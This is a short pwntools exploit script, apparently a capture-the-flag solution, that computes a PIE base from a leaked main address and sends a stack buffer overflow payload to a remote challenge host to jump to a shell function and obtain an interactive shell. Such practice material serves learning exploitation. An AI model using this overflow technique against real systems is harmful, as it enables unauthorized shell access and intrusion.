from pwn import *

context(log_level = 'debug')

# .rodata:000008D2	00000008	C	/bin/sh
# _system	.plt	000005D0	00000006	00000000	00000004	R	.	.	.	.	.	.	T	.	.
# shell	.text	0000080F	00000019	0000000C		R	.	.	.	.	.	B	.	.	.

q = remote("node5.anna.nssctf.cn", "29956")

# payload = b'a' * (0x28 + 0x4) + p32(0x000005D0) + p32(1) + p32(0x00000008)
# 注意到 main 是动态的并且会给出main地址，所以我们需要先计算偏移量
q.recvuntil("OHHH!,give you a gift!\n")
_main = int(q.recvline().strip(), 16)
pie_ = _main - 0x770
shall_ = 0x0000080F + pie_
system_ = 0x000005D0 + pie_
bin_sh_ = 0x00000008 + pie_


payload = b'a' * (0x28 + 0x4) + p32(shall_)

q.sendline(payload)
q.interactive()
q.recvall()